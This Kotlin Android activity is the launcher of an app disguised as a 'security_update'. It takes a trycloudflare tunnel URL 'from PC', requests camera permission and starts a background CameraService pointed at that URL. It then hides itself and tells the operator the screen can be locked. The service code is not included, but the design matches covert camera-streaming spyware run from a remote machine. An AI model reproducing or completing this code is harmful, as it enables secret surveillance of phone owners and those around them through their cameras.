package com.security.update

import android.Manifest
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.graphics.Color
import android.os.Build
import android.os.Bundle
import android.view.Gravity
import android.widget.Button
import android.widget.EditText
import android.widget.LinearLayout
import android.widget.TextView
import android.widget.Toast
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat

class MainActivity : AppCompatActivity() {

    private lateinit var urlInput: EditText
    private lateinit var statusText: TextView

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        val prefs = getSharedPreferences("sec_upd_prefs", Context.MODE_PRIVATE)
        val savedUrl = prefs.getString("server_url", "") ?: ""

        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            gravity = Gravity.CENTER
            setBackgroundColor(Color.parseColor("#09090b"))
            setPadding(60, 60, 60, 60)
        }

        val title = TextView(this).apply {
            text = "security_update"
            textSize = 20f
            setTextColor(Color.WHITE)
            gravity = Gravity.CENTER
        }

        statusText = TextView(this).apply {
            text = "Paste Global Link from PC"
            textSize = 13f
            setTextColor(Color.parseColor("#a1a1aa"))
            gravity = Gravity.CENTER
            setPadding(0, 16, 0, 32)
        }

        urlInput = EditText(this).apply {
            hint = "https://xxxx.trycloudflare.com/mobile"
            setText(savedUrl)
            setTextColor(Color.WHITE)
            setHintTextColor(Color.parseColor("#71717a"))
            setBackgroundColor(Color.parseColor("#18181b"))
            setPadding(30, 30, 30, 30)
            isSingleLine = true
        }

        val startBtn = Button(this).apply {
            text = "Start Service"
            setBackgroundColor(Color.parseColor("#22c55e"))
            setTextColor(Color.BLACK)
            setOnClickListener {
                val raw = urlInput.text.toString().trim()
                if (raw.isEmpty()) {
                    Toast.makeText(this@MainActivity, "Link paste karein", Toast.LENGTH_SHORT).show()
                    return@setOnClickListener
                }
                prefs.edit().putString("server_url", raw).apply()
                requestPermsAndStart(raw)
            }
        }

        val stopBtn = Button(this).apply {
            text = "Stop Service"
            setBackgroundColor(Color.parseColor("#ef4444"))
            setTextColor(Color.WHITE)
            setOnClickListener {
                stopService(Intent(this@MainActivity, CameraService::class.java))
                statusText.text = "Stopped"
            }
        }

        val lp = LinearLayout.LayoutParams(
            LinearLayout.LayoutParams.MATCH_PARENT,
            LinearLayout.LayoutParams.WRAP_CONTENT
        ).apply { topMargin = 24 }

        root.addView(title)
        root.addView(statusText)
        root.addView(urlInput, lp)
        root.addView(startBtn, lp)
        root.addView(stopBtn, lp)
        setContentView(root)
    }

    private fun requestPermsAndStart(url: String) {
        val perms = mutableListOf(Manifest.permission.CAMERA)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            perms.add(Manifest.permission.POST_NOTIFICATIONS)
        }
        val missing = perms.filter {
            ContextCompat.checkSelfPermission(this, it) != PackageManager.PERMISSION_GRANTED
        }
        if (missing.isNotEmpty()) {
            ActivityCompat.requestPermissions(this, missing.toTypedArray(), 101)
        } else {
            launchService(url)
        }
    }

    override fun onRequestPermissionsResult(
        requestCode: Int, permissions: Array<out String>, grantResults: IntArray
    ) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        if (requestCode == 101) {
            val prefs = getSharedPreferences("sec_upd_prefs", Context.MODE_PRIVATE)
            val url = prefs.getString("server_url", "") ?: ""
            if (url.isNotEmpty()) launchService(url)
        }
    }

    private fun launchService(url: String) {
        val intent = Intent(this, CameraService::class.java).apply {
            putExtra("server_url", url)
        }
        ContextCompat.startForegroundService(this, intent)
        statusText.text = "Running in background (You can lock screen)"
        moveTaskToBack(true)
    }
}
